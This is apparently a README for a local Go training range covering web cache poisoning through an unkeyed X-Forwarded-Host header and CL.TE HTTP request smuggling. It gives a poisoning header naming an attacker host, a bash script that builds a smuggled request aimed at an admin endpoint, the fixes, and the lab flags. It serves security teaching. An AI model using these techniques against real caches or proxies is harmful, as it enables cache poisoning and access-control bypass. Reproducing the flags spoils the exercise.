# Chapter 32 Practice Range: Request-Level Attacks (Cache Poisoning & Request Smuggling)

A standalone, loopback-only Go environment for the two request-level attacks in
chapter 32:

1. **Web cache poisoning** via an unkeyed `X-Forwarded-Host` header
   (`GET /v0/static/config.js`), with the hardened `Vary`/allowlist fix in v1.
2. **HTTP request smuggling** as a genuine **two-parser CL.TE desync
   simulation** (`POST /v0/smuggle`), with a strict edge that refuses ambiguous
   framing in v1.

Everything binds `127.0.0.1` only and refuses non-loopback clients. Authorized
practice target — never point it at a system you do not own.

---

## Quick Start

```bash
# 1. Start the range server on http://127.0.0.1:8632
go run ./cmd/range

# 2. In another terminal, run the automated exploit proof-of-concept
./run.sh

# 3. Run the Go unit tests
go test -v .
```

---

## Challenge 1 — Web Cache Poisoning (`/v0/static/config.js`)

- **Vulnerability:** the edge cache keys only on the path and the renderer
  reflects the unkeyed `X-Forwarded-Host` header into the cached JavaScript.
- **Exploit:** request the file with `X-Forwarded-Host: evil-cdn.attacker.com`
  (cache `MISS`), then request the clean URL — the poisoned entry is served with
  `X-Cache: HIT` and contains the flag.
- **Defense (`/v1/static/config.js`):** untrusted hosts fall back to the
  configured host and the response carries `Vary: X-Forwarded-Host`.
- **Flag:** `FLAG{cache_poisoning_unkeyed_host_5914}`

---

## Challenge 2 — HTTP Request Smuggling, CL.TE (`/v0/smuggle`)

This range does **not** claim that Go rejects conflicting framing — it doesn't.
The simulation models the real deployment honestly:

- A **simulated front-end** parses the attacker's raw bytes the way a lenient
  proxy does: it **trusts `Content-Length`** even when `Transfer-Encoding` is
  also present, and forwards **both** framing headers unchanged.
- The **backend is Go's real `net/http` request parser** (`http.ReadRequest`,
  the same routine the server uses). Measured behavior (verified in
  `lab_test.go` against a live `httptest.Server`): with both headers present Go
  accepts the request, **honors `Transfer-Encoding: chunked` and drops
  `Content-Length`** (RFC 9112 §6.3); a duplicate conflicting `Content-Length`
  gets `400`; an unknown `Transfer-Encoding` gets `501`.
- The **desync** happens because the two parsers disagree: bytes the front-end
  considered part of request #1's body become the start of a new request in the
  backend's connection buffer. The flag is gated on exactly that disagreement —
  the backend having parsed a request the front-end never intended — not on any
  magic header.

### Reproduce it

`POST /v0/smuggle` takes the attacker's raw stream as a `text/plain` body (or
JSON `{"stream": "..."}`). The stream below contains request #1 (conflicting
framing), a smuggled request hidden inside its `Content-Length` budget, and the
victim request that follows on the same connection:

```bash
SMUGGLED=$'GET /v1/admin/users HTTP/1.1\r\nHost: internal-admin\r\n\r\n'
BODY=$'0\r\n\r\n'"${SMUGGLED}"
STREAM="POST /v0/smuggle HTTP/1.1"$'\r\n'"Host: edge"$'\r\n'"Content-Length: ${#BODY}"$'\r\n'"Transfer-Encoding: chunked"$'\r\n\r\n'"${BODY}"$'GET /v0/intel HTTP/1.1\r\nHost: edge\r\n\r\n'

curl -s -X POST --data-binary "${STREAM}" -H 'Content-Type: text/plain' \
  http://127.0.0.1:8632/v0/smuggle
```

The response reports `"status": "desync_exploited"`, the two views
(`front_end_saw` vs `backend_saw`), the `smuggled_requests` the front-end never
saw, and the flag. Verify it:

```bash
curl -s -G http://127.0.0.1:8632/verify \
  --data-urlencode "lab=smuggle" \
  --data-urlencode "flag=FLAG{smuggle_cl_te_pipeline_desync_4921}"
```

- **Flag:** `FLAG{smuggle_cl_te_pipeline_desync_4921}`

### The fix (`/v1/smuggle`)

The strict edge **refuses to forward** any request that carries both framing
headers (or conflicting `Content-Length` values) and returns `400`. Because the
ambiguity never crosses the hop, the two parsers cannot disagree. Go's origin
being deterministic is a strength — but it cannot repair a front-end that
disagrees with it, which is why the refusal belongs at the edge. The response
says exactly that, including the measured Go behavior.

---

## Endpoints

- `GET /labs` — catalog with hints
- `POST /reset` — clear the cache and simulation state
- `GET /verify?lab=<id>&flag=<flag>` — flag verification
- `GET /v0/static/config.js`, `GET /v1/static/config.js` — cache poisoning lab
- `POST /v0/smuggle`, `POST /v1/smuggle` — desync lab
